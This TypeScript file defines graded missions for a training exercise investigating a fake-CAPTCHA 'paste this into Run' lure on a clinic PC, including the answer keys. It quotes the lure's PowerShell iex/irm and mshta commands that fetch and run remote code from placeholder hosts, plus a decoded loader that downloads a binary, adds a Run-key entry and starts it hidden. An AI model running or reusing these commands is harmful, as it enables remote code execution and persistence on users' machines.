/**
 * Room "paste-trap": a fake "verify you are human" lure on MedCore's front-desk PC, worked on the
 * analysis workstation (src/lib/machine) over image "paste-trap"
 * (src/lib/missions/machines/pasteTrap.ts): the saved lure page and its script, the site's Squid
 * log, the user's NTUSER.DAT and the Sysmon and PowerShell/Operational channels.
 *
 *   m1  the lure: the compromised page, the injected script, who else met it   (fields, fields)
 *   m2  peeling the loader: rotation, the branch, the clipboard command        (fields, fields)
 *   m3  what she ran, and when: RunMRU, the second stage                       (fields, fields)
 *   m4  the chain, the script blocks, the call-out                             (fields, fields, fields)
 *   m5  the block list and the finding (ATT&CK is a slot of the finding)       (iocs, report)
 *
 * Every answer below was read off the image with the workstation's own tools;
 * pasteTrap.case.test.ts runs those commands and checks they still agree.
 */
import type { MissionTask } from "../types";

const MENTOR = "Joost Hendriks, SOC Lead, MedCore";
const MACHINE = "paste-trap";
const JS = "lure/static.cartmetrics.example/v2/cm-loader.js";
const HTML = "lure/shop.brouwer-medsupply.example/catalogus/handschoenen/nitril-onderzoekshandschoenen/index.html";
const PROXY = "proxy/SRV-MEDCORE-PRX01_access_20261123.log";
const HIVE = "WS-RECEP-07/C/Users/s.visser/NTUSER.DAT";
const LOGS = "WS-RECEP-07/C/Windows/System32/winevt/Logs";
const LIST = `js-beautify -x ${JS} | sed -n 2p | grep -o "'[^']*'" | cat -n`;

/** Values read off the image. */
export const PT = {
  cmdEdge: "powershell -w hidden -c \"iex (irm 'https://cfg.tasknode-cdn.example/v/e7741')\" # Human check 7741: I am not a robot",
  cmdOther: "mshta https://cfg.tasknode-cdn.example/v/c7741.hta # Human check 7741: I am not a robot",
  sysmonCmd: "\"C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe\" -w hidden -c \"iex (irm 'https://cfg.tasknode-cdn.example/v/e7741')\" # Human check 7741: I am not a robot",
  stageUrl: "https://cfg.tasknode-cdn.example/v/e7741",
  otherUrl: "https://cfg.tasknode-cdn.example/v/c7741.hta",
  payloadUrl: "https://cfg.tasknode-cdn.example/p/euh-2611.bin",
  loader: "https://static.cartmetrics.example/v2/cm-loader.js",
  psPid: "7596",
};

// ─── M1. The lure ─────────────────────────────────────────────────────────────

const REACHED = [
  "The page and the script loaded and the overlay showed, but nothing was copied",
  "The command was copied and pasted, like WS-RECEP-07",
  "The script was blocked by the proxy",
  "The page loaded, but the script never did",
];

export const PASTE_TRAP_M1: MissionTask = {
  type: "mission",
  id: "paste-trap-m1",
  heading: "The Page and the Script",
  mentor: MENTOR,
  machine: MACHINE,
  story: "Joost has the case on your bench. \"Sanne orders gloves from the same supplier every month, from a bookmark. This morning the page asked her to prove she was human. The TI sandbox saved that page and the script it pulls from elsewhere; the proxy saw every request. Start with the page: which site, and which script on it does not belong to the site.\"",
  objective: "Name the compromised site and the script injected into its page, then find who else on the network met the same script.",
  steps: [
    {
      kind: "fields", id: "lure", xp: 30,
      prompt: "Which **site** served the page Sanne was on, and what is the full **URL of the injected script**?",
      fields: [
        {
          id: "site", label: "Compromised site (host name)", format: "domain", accept: ["shop.brouwer-medsupply.example"],
          coach: "The page's own host is in the wget capture's folder name and in the proxy's first request of the visit.",
          traps: [
            { value: "static.cartmetrics.example", say: "That host serves the injected script. The page itself, the one Sanne trusts, came from the supplier's shop." },
            { value: "cfg.tasknode-cdn.example", say: "That host served what PowerShell fetched after the paste. The question asks for the site she was browsing." },
            { value: "cdn.shopinsight.example", say: "That is the shop's analytics vendor, loaded with the site's own account id in an inline init block. It is not the site." },
          ],
        },
        {
          id: "script", label: "Injected script (full URL)", format: "url", accept: ["https://static.cartmetrics.example/v2/cm-loader.js"],
          coach: "Compare every <script src> in the page: which one comes from a host the site never uses for anything else, with no ?ver= and no WordPress handle that matches a plugin?",
          traps: [
            { value: "https://cdn.shopinsight.example/si.js?site=BRW-2207", say: "The analytics loader carries the shop's account id (site=BRW-2207) and is paired with the inline siq.push(['init', ...]) block that configures it. It is ordinary analytics." },
            { value: "https://shop.brouwer-medsupply.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1", say: "jQuery from the site's own wp-includes, with WordPress's ?ver= tag: part of the site." },
            { value: "https://static.cartmetrics.example/v2/e?t=shown", say: "That is the request the script sends once it has drawn the overlay (a tracking pixel). The script itself is the .js file that was loaded first." },
          ],
        },
      ],
      hint: "An injected script hides among the page's real ones. Read every <script src>: its host, its version tag, its id, and whether the site loads anything else from that host.",
      where: `\`grep -n '<script' ${HTML}\` lists them. The proxy shows what the browser actually fetched, in order: \`grep 192.168.10.87 ${PROXY} | grep -A10 'nitril-onderzoekshandschoenen/ HTTP' | cut -c1-160\`.`,
      try: ["cat README.txt", `grep -n '<script' ${HTML}`, `grep 192.168.10.87 ${PROXY} | grep -A10 'nitril-onderzoekshandschoenen/ HTTP' | cut -c1-160`],
      worked: "```\n$ grep -n '<script' " + HTML + "\n11:<script src=\"https://shop.brouwer-medsupply.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1\" id=\"jquery-core-js\"></script>\n...\n16:<script async src=\"https://cdn.shopinsight.example/si.js?site=BRW-2207\" id=\"shopinsight-js\"></script>\n...\n60:<script src=\"https://static.cartmetrics.example/v2/cm-loader.js\" id=\"cm-loader-js\" async></script>\n```\nThe page is on **shop.brouwer-medsupply.example**. Every other script is the site's own (wp-includes, the WooCommerce plugin with ?ver=9.4.2) or the shop's analytics vendor with its inline init block and account id. **https://static.cartmetrics.example/v2/cm-loader.js** sits at the very end of the body, from a host nothing else on the site uses, with an id that imitates WordPress's `-js` handles. The proxy shows Edge fetching it in the same second as the page, then `e?t=shown` and, 43 seconds later, `e?t=copied`.",
      debrief: "Compromised sites are the reason the user did nothing wrong by visiting: the supplier is real, the bookmark is real, one line was added to its theme. That line points at a host the attacker controls, so the page stays clean on the site's own server checks while the payload changes daily. Block the script host, and tell the supplier: their site is the one that needs cleaning.",
    },
    {
      kind: "fields", id: "scope", xp: 25,
      prompt: "One other MedCore client loaded the same script that morning. Which **client IP**, and how far did it get?",
      fields: [
        {
          id: "ip", label: "Other client IP", format: "ip", accept: ["192.168.10.45"],
          coach: "Every request for the script carries the client's address in the first column.",
          traps: [
            { value: "192.168.10.87", say: "That is WS-RECEP-07 itself. Look for another address requesting the same .js." },
            { value: "192.168.10.12", say: "192.168.10.12 is the proxy. In intercept mode the log's first column is the client, not the proxy." },
          ],
        },
        {
          id: "reached", label: "How far it got", format: "choice", options: REACHED, accept: [REACHED[0]],
          coach: "The script reports back with e?t=shown when it draws the overlay and e?t=copied when the checkbox copies the command. Then look for anything fetched with PowerShell's user agent from that client.",
          traps: [
            { value: REACHED[1], say: "Only one client ever sends e?t=copied, and only one client fetches anything with a WindowsPowerShell user agent: WS-RECEP-07." },
          ],
        },
      ],
      hint: "Count by client: which addresses requested cm-loader.js, and which of them sent each of the script's two reports?",
      where: `\`grep cm-loader ${PROXY} | cut -d' ' -f1 | sort | uniq -c\`, then \`grep 192.168.10.45 ${PROXY} | grep -E 'cartmetrics|PowerShell'\`.`,
      try: [`grep cm-loader ${PROXY} | cut -d' ' -f1 | sort | uniq -c`, `grep 'e?t=' ${PROXY} | cut -d' ' -f1,4,7`],
      worked: "```\n$ grep cm-loader " + PROXY + " | cut -d' ' -f1 | sort | uniq -c\n      1 192.168.10.45\n      1 192.168.10.87\n$ grep 'e?t=' " + PROXY + " | cut -d' ' -f1,4,7\n192.168.10.45 [23/Nov/2026:09:47:04 https://static.cartmetrics.example/v2/e?t=shown&r=...\n192.168.10.87 [23/Nov/2026:10:12:39 https://static.cartmetrics.example/v2/e?t=shown&r=...\n192.168.10.87 [23/Nov/2026:10:13:22 https://static.cartmetrics.example/v2/e?t=copied&r=...\n```\n**192.168.10.45** (WS-MED-045) loaded the page at 09:47 local (08:47 UTC): the overlay showed, but there is no `copied` and no PowerShell request from that address. Nothing was copied.",
      debrief: "The script's own reports make scoping fast: `shown` is everyone who saw the lure, `copied` is everyone who clicked the box. A click is not yet a paste, so check each `copied` client for the PowerShell (or mshta) request that follows. WS-MED-045 still gets a call: the user saw a fake check and should know never to follow it.",
    },
  ],
};

// ─── M2. Peeling the loader ──────────────────────────────────────────────────

const BROWSERS = ["Microsoft Edge", "Google Chrome", "Mozilla Firefox", "Internet Explorer 11"];

export const PASTE_TRAP_M2: MissionTask = {
  type: "mission",
  id: "paste-trap-m2",
  heading: "Peel the Loader",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"We never run it,\" Joost says. \"Not in a browser, not in node. We format it, decode it layer by layer, and read. The script holds more than one command. I want the exact one Sanne got, proven from the code and from her browser, not guessed.\"",
  objective: "Resolve the string array, read the branch that picks the command, and decode the command that reached the clipboard.",
  steps: [
    {
      kind: "fields", id: "branch", xp: 40,
      prompt: "The variable `_0x3b0d` decides which command is built. Which **string** does `_0x4a2c(0x19)` return, what **number** is subtracted from each character code on the branch that string selects, and which **browser** did Sanne use?",
      fields: [
        {
          id: "string", label: "What _0x4a2c(0x19) returns", format: "text", accept: ["Edg/", "Edg"],
          coach: "The accessor subtracts its offset from the index; the array it reads has been rotated by the function that runs first. Undo both, in that order: index minus offset, then shift by the rotation count modulo the array length.",
          traps: [
            { value: "addEventListener", say: "That is position 0x19 - 0x12 = 7 in the array as it is written in the file. The rotation function runs before any lookup, so the array has already moved by 0x1d6 mod 41 = 19 places." },
            { value: "1", say: "That reads index 0x19 straight from the written array, with neither the offset nor the rotation applied." },
            { value: "appendChild", say: "That applies the rotation but forgets the accessor's `- 0x12`: index 0x19 is position 7 after the offset." },
            { value: "Windows", say: "'Windows' is the first test (no Windows, no lure). The branch test is the second indexOf." },
          ],
        },
        {
          id: "offset", label: "Number subtracted on that branch (decimal)", format: "int", accept: ["31"],
          coach: "The ternary is `_0x3b0d ? _0x2e41(A, X) : _0x2e41(B, Y)`. The second argument is the number the decoder subtracts. Convert the hex.",
          traps: [
            { value: "23", say: "0x17 = 23 belongs to the other branch, taken when the user agent does not contain the string." },
            { value: "1f", say: "That is the hex value as written (0x1f). The field asks for decimal." },
          ],
        },
        {
          id: "browser", label: "Sanne's browser", format: "choice", options: BROWSERS, accept: [BROWSERS[0]],
          coach: "The proxy logs each request's User-Agent. A Chromium-based Edge says Chrome/... Safari/... and then Edg/... at the end.",
          traps: [
            { value: BROWSERS[1], say: "Every Chromium browser says Chrome/142 in its user agent. Edge adds Edg/142 at the end, and Sanne's requests carry it. WS-MED-045's do not." },
          ],
        },
      ],
      hint: "Format it first (`js-beautify`), then list the array one string per line with numbers. The rotation function moves the array before anything reads it; the accessor subtracts its offset. Undo both.",
      where: `\`${LIST}\` gives the array as written, numbered from 1. Element k of the rotated array is written element (k + 0x1d6) mod 41. The accessor's offset is the \`- 0x12\` in \`_0x4a2c\`.`,
      try: [`js-beautify ${JS} | head -30`, LIST, `grep 192.168.10.87 ${PROXY} | grep cm-loader | grep -o '"Mozilla[^"]*"'`],
      worked: "```\n$ js-beautify " + JS + " | sed -n '3,16p'\n(function(_0x2d8f, _0x4b11) { ... while (--_0x3a90) { _0x2d8f['push'](_0x2d8f['shift']()); } ... }(_0x5e1b, 0x1d6));\nvar _0x4a2c = function(_0x3f1d, _0x2b7e) {\n    _0x3f1d = _0x3f1d - 0x12;\n...\n$ " + LIST + " | sed -n 27p\n    27\t'Edg/'\n```\nThe array has 41 strings; the rotation shifts it left 0x1d6 = 470 times, which is 470 mod 41 = **19** places. `_0x4a2c(0x19)` reads rotated index 0x19 - 0x12 = 7, which is written index (7 + 19) mod 41 = 26, line 27: **Edg/**. So `_0x3b0d` is true for Edge, and the Edge branch decodes with **0x1f = 31**. The proxy shows Sanne's user agent ending in `Edg/142.0.0.0`: **Microsoft Edge**.",
      debrief: "This is the workstation way to undo a string array: never run the decoder function, compute it. Rotation count mod length, minus the accessor offset, and you can resolve any call by hand or with awk. The branch matters: a lure that serves PowerShell to Edge and mshta to everyone else would send you hunting the wrong binary if you decoded the first blob you found.",
    },
    {
      kind: "fields", id: "command", xp: 45,
      prompt: "Decode the command the Edge branch writes to the clipboard. Type it **exactly** as the script builds it.",
      fields: [
        {
          id: "cmd", label: "Clipboard command", format: "text", accept: [PT.cmdEdge],
          coach: "Take the Base64 string the Edge branch passes in (resolve its accessor call the same way), decode the Base64, then turn each number into a character after subtracting 31.",
          traps: [
            { value: PT.cmdOther, say: "That is the other branch's command (mshta, offset 0x17), served to Windows browsers that are not Edge. Sanne's user agent says Edge." },
            { value: `${PT.cmdEdge}\\1`, say: "The \\1 is not part of the command: Explorer appends it to every RunMRU value. The script built the string without it." },
            { value: PT.sysmonCmd, say: "That is how Sysmon recorded the process: Windows resolved `powershell` to its full path before starting it. The clipboard held the short form." },
            { value: "powershell -w hidden -c \"iex (irm 'https://cfg.tasknode-cdn.example/v/e7741')\"", say: "Close, but the comment after # is part of what was pasted. It is the text the user saw in the Run box, and it is why the command looks like a verification step." },
          ],
        },
      ],
      hint: "The two long Base64 strings in the array are the commands; the third is the overlay's HTML. Which one the Edge branch uses is in the ternary's first call. `decode` runs a recipe left to right: from-base64, then charcode with the offset.",
      where: `Resolve \`_0x4a2c(0x31)\` like the last step, then: \`${LIST} | sed -n <line>p\` and \`decode 'from-base64 | charcode -31' <that string>\`. Without the quotes: \`... | tr -d "'" | decode 'from-base64 | charcode -31'\`.`,
      try: [`${LIST} | cut -c1-70`, "decode -l"],
      worked: "```\n$ js-beautify -x " + JS + " | sed -n 2p | grep -o \"'[^']*'\" | sed -n 10p | tr -d \"'\" | decode 'from-base64 | charcode -31'\n" + PT.cmdEdge + "\n```\n`_0x4a2c(0x31)` is rotated index 0x31 - 0x12 = 31, written index (31 + 19) mod 41 = 9, line 10. Base64 gives numbers (`143,142,150,...`); each minus 31 is a character: **" + PT.cmdEdge + "**. The other blob (line 11) decodes only with 23, to the mshta command. Line 2 is the overlay HTML: `Press Windows + R, Press Ctrl + V, Press Enter`.",
      debrief: "Four layers, each one a single step on a workstation: hex escapes (`-x` or `decode unescape`), the rotated array (arithmetic), Base64, and charCode arithmetic. The command is short on purpose: the Run box holds about 260 characters, and the visible tail after # is all the user sees, a 'Human check' that looks like part of the verification.",
    },
  ],
};

// ─── M3. What she ran, and when ──────────────────────────────────────────────

const FETCHERS = ["Windows PowerShell 5.1 (Invoke-RestMethod)", "Microsoft Edge", "mshta.exe", "The proxy itself"];

export const PASTE_TRAP_M3: MissionTask = {
  type: "mission",
  id: "paste-trap-m3",
  heading: "What She Ran, and When",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"The clipboard is gone; nobody logs it,\" Joost says. \"But the Run box keeps its own list in her registry hive, and that list has a timestamp. I want the exact entry and the minute, then the URL that command fetched, confirmed from the proxy.\"",
  objective: "Prove from NTUSER.DAT what was run from the Run box and when, then confirm the second-stage fetch in the proxy log.",
  steps: [
    {
      kind: "fields", id: "runmru", xp: 40,
      prompt: "Which **RunMRU value** holds the pasted command, and at what **time (UTC)** was it run?",
      fields: [
        {
          id: "letter", label: "RunMRU value name", format: "text", accept: ["f"],
          coach: "Each command is a value named a, b, c...; MRUList orders them, most recent first.",
          traps: [
            { value: "a", say: "Letters are handed out in the order commands were first typed, not by time. MRUList puts the most recent first." },
            { value: "MRUList", say: "MRUList is the order of the other values, not a command. Its first letter is the most recent entry." },
          ],
        },
        {
          id: "time", label: "Time it was run (UTC)", format: "utc", placeholder: "yyyy-mm-dd hh:mm", accept: ["2026-11-23 09:13"], tolerance: 0,
          coach: "The RunMRU key's LastWrite time is when Explorer last changed the list: when the most recent entry was run. rip prints it in UTC.",
          traps: [
            { value: "10:13", say: "10:13 is the clinic's local time (UTC+1), as the proxy writes it. LastWrite is UTC." },
            { value: "2026-11-23 10:13", say: "10:13 is the clinic's local time (UTC+1), as the proxy writes it. LastWrite is UTC." },
            { value: "08:21", say: "08:21:07 is the TypedPaths key: what she typed in Explorer's address bar. Commands from Win+R go to RunMRU." },
            { value: "2026-11-23 08:21", say: "08:21:07 is the TypedPaths key: what she typed in Explorer's address bar. Commands from Win+R go to RunMRU." },
            { value: "09:12", say: "09:12:38 is when she opened the supplier page. The paste came a minute later." },
          ],
        },
      ],
      hint: "RegRipper reads a hive offline: `rip -r HIVE -p PLUGIN`. The runmru plugin prints the key's LastWrite, MRUList and every value; typedpaths shows Explorer's address bar.",
      where: `\`rip -r ${HIVE} -p runmru\` and \`rip -r ${HIVE} -p typedpaths\`. Sysmon's process creation for the PowerShell gives the same moment to the millisecond.`,
      try: ["rip -l", `rip -r ${HIVE} -p runmru`, `rip -r ${HIVE} -p typedpaths`],
      worked: "```\n$ rip -r " + HIVE + " -p runmru\nLaunching runmru v.20200525\nrunmru v.20200525\n(NTUSER.DAT) Gets contents of user's RunMRU key\n\nRunMru\nSoftware\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\nLastWrite Time 2026-11-23 09:13:41Z\nMRUList = fcbeda\n...\nf   " + PT.cmdEdge + "\\1\n```\nValue **f**, first in MRUList, so the most recent. LastWrite **2026-11-23 09:13:41 UTC**; Sysmon 1 for the PowerShell it started says 09:13:41.652. Value c (`control printers`) was run earlier that morning, 08:02: the letters are not in time order.",
      debrief: "RunMRU is the only place the pasted text survives on the host: no clipboard history, no browser download, and Sysmon records the process, not what was typed. LastWrite dates only the most recent entry, so it answers 'when' only for the value first in MRUList. Copy the value exactly, with its \\1 noted as Explorer's marker, not the attacker's.",
    },
    {
      kind: "fields", id: "stage2", xp: 35,
      prompt: "What is the **second-stage URL** the command fetched, and which **program** fetched it, according to the proxy?",
      fields: [
        {
          id: "url", label: "Second-stage URL", format: "url", accept: ["https://cfg.tasknode-cdn.example/v/e7741"],
          coach: "It is inside the command (the argument to irm), and the proxy has the request.",
          traps: [
            { value: "https://cfg.tasknode-cdn.example/v/c7741.hta", say: "That URL is in the mshta command of the other branch. Nothing at MedCore requested it." },
            { value: "https://cfg.tasknode-cdn.example/p/euh-2611.bin", say: "That is the third fetch: the program the second stage downloaded. The command itself fetched /v/e7741." },
            { value: "https://static.cartmetrics.example/v2/cm-loader.js", say: "That is the lure script in the browser. The second stage is what the pasted command fetched." },
          ],
        },
        {
          id: "who", label: "Program that fetched it (proxy User-Agent)", format: "choice", options: FETCHERS, accept: [FETCHERS[0]],
          coach: "Read the User-Agent of that request.",
          traps: [
            { value: FETCHERS[1], say: "Edge's requests carry Chrome/... Edg/... and a Referer. This one has no Referer and a WindowsPowerShell/5.1 agent." },
            { value: FETCHERS[2], say: "mshta would be the other branch. The agent here is WindowsPowerShell." },
          ],
        },
      ],
      hint: "irm is Invoke-RestMethod. Windows PowerShell 5.1 sends its own User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; <culture>) WindowsPowerShell/5.1.x.",
      where: `\`grep tasknode ${PROXY}\``,
      try: [`grep tasknode ${PROXY}`],
      worked: "```\n$ grep tasknode " + PROXY + "\n192.168.10.87 - - [23/Nov/2026:10:13:43 +0100] \"GET https://cfg.tasknode-cdn.example/v/e7741 HTTP/1.1\" 200 1139 \"-\" \"Mozilla/5.0 (Windows NT; Windows NT 10.0; nl-NL) WindowsPowerShell/5.1.19041.6216\" TCP_MISS:ORIGINAL_DST\n192.168.10.87 - - [23/Nov/2026:10:13:47 +0100] \"GET https://cfg.tasknode-cdn.example/p/euh-2611.bin HTTP/1.1\" 200 2391552 \"-\" \"Mozilla/5.0 ... WindowsPowerShell/5.1.19041.6216\" TCP_MISS:ORIGINAL_DST\n```\n**https://cfg.tasknode-cdn.example/v/e7741**, fetched at 10:13:43 local (09:13:43 UTC) by **Windows PowerShell 5.1**, two seconds after the RunMRU time. Four seconds later the same agent downloads a 2.3 MB file from /p/euh-2611.bin.",
      debrief: "Three clocks now agree on one minute: the registry (09:13:41 UTC), Sysmon (09:13:41.652) and the proxy (10:13:43 +0100). Write all three in UTC in the case notes. The user agent is the cheapest detection here: a WindowsPowerShell agent talking to an uncategorized host, seconds after a browser visit, is worth an alert on its own.",
    },
  ],
};

// ─── M4. The chain, the script blocks, the call-out ──────────────────────────

const PARENTS = ["explorer.exe", "msedge.exe", "svchost.exe (the Schedule service)", "cmd.exe", "userinit.exe"];
const DOES = [
  "Downloads EdgeUpdateHelper.exe into LocalAppData, sets an HKCU Run value for it, and starts it hidden",
  "Steals Edge's saved passwords and uploads them",
  "Encrypts files on the S: and T: drives",
  "Maps the department drives and the printer",
  "Downloads an HTA and runs it with mshta",
];

export const PASTE_TRAP_M4: MissionTask = {
  type: "mission",
  id: "paste-trap-m4",
  heading: "The Chain and the Script Blocks",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Now the host,\" Joost says. \"Sysmon gives us the process chain. Script block logging is on by GPO, so PowerShell wrote down every block it compiled, decoded, including the one the attacker hid. And I want the thing it left behind: what it is, and who it calls.\"",
  objective: "Rebuild the process chain, read what the decoded script block does, and name the program's command-and-control domain and rhythm.",
  steps: [
    {
      kind: "fields", id: "chain", xp: 40,
      prompt: "The PowerShell started from the Run box: what is its **parent**, its **ProcessId**, and the **image name of the program it started**?",
      fields: [
        {
          id: "parent", label: "Parent of that PowerShell", format: "choice", options: PARENTS, accept: [PARENTS[0]],
          coach: "Win+R is a dialog of the shell. Read ParentImage of the Sysmon 1 whose CommandLine is the pasted command.",
          traps: [
            { value: PARENTS[1], say: "The browser only wrote to the clipboard. The user pasted into the Run box, and the Run box belongs to explorer.exe." },
            { value: PARENTS[2], say: "That is the parent of the other hidden PowerShell: the logon task that maps drives every morning. Same -WindowStyle Hidden, different parent, different story." },
          ],
        },
        {
          id: "pid", label: "PowerShell ProcessId", format: "int", accept: [PT.psPid],
          coach: "ProcessId in the Sysmon 1 event; the 4104 events carry the same number as their Execution ProcessID.",
        },
        {
          id: "child", label: "Program it started (image name)", format: "text", accept: ["EdgeUpdateHelper.exe", "re:^c:\\\\users\\\\s\\.visser\\\\appdata\\\\local\\\\edgeupdatehelper\\\\edgeupdatehelper\\.exe$"],
          coach: "Sysmon 1 events whose ParentProcessGuid is that PowerShell's ProcessGuid.",
          traps: [
            { value: "conhost.exe", say: "Every console program gets a conhost.exe, even with a hidden window. It is plumbing, not the payload." },
            { value: "systeminfo.exe", say: "systeminfo ran about a minute later under cmd.exe, whose parent is the helper: a grandchild of the helper, not PowerShell's child." },
            { value: "cmd.exe", say: "cmd.exe /c systeminfo was started by EdgeUpdateHelper.exe, not by PowerShell." },
          ],
        },
      ],
      hint: "Pivot by ProcessGuid: find the Sysmon 1 for the pasted command, then the Sysmon 1 events whose ParentProcessGuid is its ProcessGuid.",
      where: `\`chainsaw search -q -t 'Event.System.EventID: =1' -t 'Event.EventData.ParentImage: i*explorer.exe' ${LOGS} | grep -E '  (Image|CommandLine|ProcessId|UtcTime):'\`, then the same with \`ParentImage: i*powershell.exe\`.`,
      try: [`chainsaw search -q -t 'Event.System.EventID: =1' -t 'Event.EventData.Image: i*powershell.exe' ${LOGS} | grep -E '  (CommandLine|ParentImage|ProcessId|UtcTime):'`],
      worked: "```\n$ chainsaw search -q -t 'Event.System.EventID: =1' -t 'Event.EventData.ParentImage: i*powershell.exe' " + LOGS + " | grep -E '^    (Image|UtcTime):' | tail -4\n    Image: C:\\Windows\\System32\\conhost.exe\n    UtcTime: \"2026-11-23 09:13:41.683\"\n    Image: C:\\Users\\s.visser\\AppData\\Local\\EdgeUpdateHelper\\EdgeUpdateHelper.exe\n    UtcTime: \"2026-11-23 09:13:47.656\"\n```\nexplorer.exe started PowerShell **" + PT.psPid + "** at 09:13:41.652 with `-w hidden`; it started conhost.exe (its console) and, six seconds later, **EdgeUpdateHelper.exe** from AppData\\Local. The three earlier hidden PowerShells (one per morning) are children of svchost.exe -k netsvcs -p -s Schedule, running Map-Drives.ps1.",
      debrief: "explorer.exe as the parent of PowerShell is the signature of the Run box (or a double-click): a user did it. Paired with `-w hidden` and a URL it is the fake-CAPTCHA pattern on any EDR. The hidden window alone proves nothing: IT's own logon task uses it every morning.",
    },
    {
      kind: "fields", id: "blocks", xp: 45,
      prompt: "PowerShell wrote three 4104 events for PID " + PT.psPid + ". What does the **decoded block** do, what **XOR key** hid it, and which block was logged at **Warning** level?",
      fields: [
        {
          id: "does", label: "What the decoded block does", format: "choice", options: DOES, accept: [DOES[0]],
          coach: "Read the third block line by line: the folder, the download, the registry write, the start.",
          traps: [
            { value: DOES[3], say: "That is Map-Drives.ps1, IT's logon script, in the 4104 events with a Path. The blocks of PID " + PT.psPid + " have no Path." },
            { value: DOES[4], say: "mshta and an HTA are the other branch of the lure, which never ran here." },
          ],
        },
        {
          id: "key", label: "XOR key (hex or decimal)", format: "text", accept: ["0x4d", "77", "4d", "0x4D"],
          coach: "The second block sets $k and XORs every byte with it.",
          traps: [{ value: "0x4a2c", say: "_0x4a2c is the JavaScript accessor function's name. The PowerShell key is set in the second script block." }],
        },
        {
          id: "warn", label: "Block logged at Warning (Level 3)", format: "choice", options: ["The second block: the Base64 and XOR loader", "The first block: iex (irm ...)", "The third block: the decoded payload", "All three"], accept: ["The second block: the Base64 and XOR loader"],
          coach: "Compare the Level of the three events. PowerShell itself raises a block to Warning when it contains strings from its built-in suspicious list, such as FromBase64String.",
        },
      ],
      hint: "Script block logging records each block as PowerShell compiles it: the command line block, the downloaded text, and the text `[scriptblock]::Create` was given, already decoded. You can still check the decoding yourself: the Base64 in block two, XOR with its key, must equal block three.",
      where: `\`chainsaw search -q -t 'Event.System.EventID: =4104' ${LOGS}\` (six blocks in three days). To verify: \`... | grep -o "FromBase64String('[^']*')" | cut -d"'" -f2 | decode 'from-base64 | xor <the key block two sets>'\`.`,
      try: [`chainsaw search -q -t 'Event.System.EventID: =4104' ${LOGS} | grep -E 'Level|ProcessID|Path:'`],
      worked: "```\n$ chainsaw search -q -t 'Event.System.EventID: =4104' " + LOGS + " | grep -o \"FromBase64String('[^']*')\" | cut -d\"'\" -f2 | decode 'from-base64 | xor 0x4d'\n$d = Join-Path $env:LOCALAPPDATA 'EdgeUpdateHelper'\n...\nInvoke-WebRequest -Uri 'https://cfg.tasknode-cdn.example/p/euh-2611.bin' -OutFile $f -UseBasicParsing\nSet-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'EdgeUpdateHelper' -Value ...\nStart-Process -FilePath $f -ArgumentList '--background' -WindowStyle Hidden\n```\nBlock 1 (Level 5) is the pasted `iex (irm ...)`. Block 2 (**Level 3, Warning**) is the downloaded loader: Base64, `-bxor` with **$k = 0x4d**, `[scriptblock]::Create`. Block 3 (Level 5) is what it decoded: it **downloads EdgeUpdateHelper.exe into LocalAppData, sets a Run value and starts it hidden**. Your decode of block 2 equals block 3 byte for byte.",
      debrief: "Script block logging defeats every layer of PowerShell obfuscation the same way: whatever the attacker wraps, PowerShell has to unwrap it to run it, and the unwrapped text is logged. The Warning level is a bonus that works even where logging is off, because PowerShell flags blocks with FromBase64String and friends on its own.",
    },
    {
      kind: "fields", id: "c2", xp: 35,
      prompt: "Which **domain** does EdgeUpdateHelper.exe call?",
      fields: [
        {
          id: "domain", label: "C2 domain", format: "domain", accept: ["api.meshpoint-sync.example"],
          coach: "Sysmon 22 for the helper's ProcessGuid, or the proxy's requests after 10:13:47 local.",
          traps: [
            { value: "cfg.tasknode-cdn.example", say: "That host served the second stage and the program, to PowerShell. The helper never talks to it." },
            { value: "static.cartmetrics.example", say: "That is the lure script's host, contacted by the browser." },
            { value: "203.0.113.58", say: "That is the address. The field asks for the name it resolves." },
          ],
        },
      ],
      hint: "A beacon is the same name again and again at a steady interval. The helper's DNS queries are in Sysmon 22; its requests are in the proxy log (POST /v2/hb).",
      where: `\`chainsaw search -q -t 'Event.System.EventID: =22' -t 'Event.EventData.Image: i*EdgeUpdateHelper.exe' ${LOGS} | grep -E 'QueryName|UtcTime' | head\``,
      try: [`chainsaw search -q -t 'Event.System.EventID: =22' -t 'Event.EventData.Image: i*EdgeUpdateHelper.exe' ${LOGS} | grep -E 'QueryName|UtcTime' | head`],
      worked: "```\n$ grep meshpoint " + PROXY + " | grep -v CONNECT | cut -d' ' -f4,6,7 | head -4\n[23/Nov/2026:10:13:49 \"GET https://api.meshpoint-sync.example/v2/cfg?h=WS-RECEP-07&u=s.visser\n[23/Nov/2026:10:14:49 \"POST https://api.meshpoint-sync.example/v2/hb\n[23/Nov/2026:10:15:02 \"POST https://api.meshpoint-sync.example/v2/up\n[23/Nov/2026:10:15:52 \"POST https://api.meshpoint-sync.example/v2/hb\n```\n**api.meshpoint-sync.example** (203.0.113.58) every **60 seconds** with a few seconds of jitter, from 09:13:49 UTC until the isolation at 09:31:08; after it, Sysmon shows the helper's DNS queries failing (QueryStatus 1460, a timeout). The `up` request follows the systeminfo run.",
      debrief: "The helper announced the host name and the user in its first URL, then uploaded systeminfo's output: whoever runs it knows exactly which hospital PC they have. That is why the isolation at 09:31 mattered, and why the Run value must go before the PC is reconnected.",
    },
  ],
};

const HOSTS = [
  "first_seen_utc  host                              dst_ip          requests  user_agent                          process (Sysmon 3)",
  "09:12:38        shop.brouwer-medsupply.example    192.0.2.44      14        ... Chrome/142.0.0.0 ... Edg/142     msedge.exe",
  "09:12:39        cdn.shopinsight.example           192.0.2.80      3         ... Chrome/142.0.0.0 ... Edg/142     msedge.exe",
  "09:12:39        static.cartmetrics.example        203.0.113.19    1         ... Chrome/142.0.0.0 ... Edg/142     msedge.exe",
  "09:13:42        cfg.tasknode-cdn.example          203.0.113.140   2         ... WindowsPowerShell/5.1.19041.6216  powershell.exe",
  "09:13:49        api.meshpoint-sync.example        203.0.113.58    19        Mozilla/5.0 (Windows NT 10.0; Win64; x64)  EdgeUpdateHelper.exe",
  "09:14:20        SRV-MEDCORE-EMR01.medcore.local   192.168.10.200  41        ... Chrome/142.0.0.0 ... Edg/142     msedge.exe",
  "",
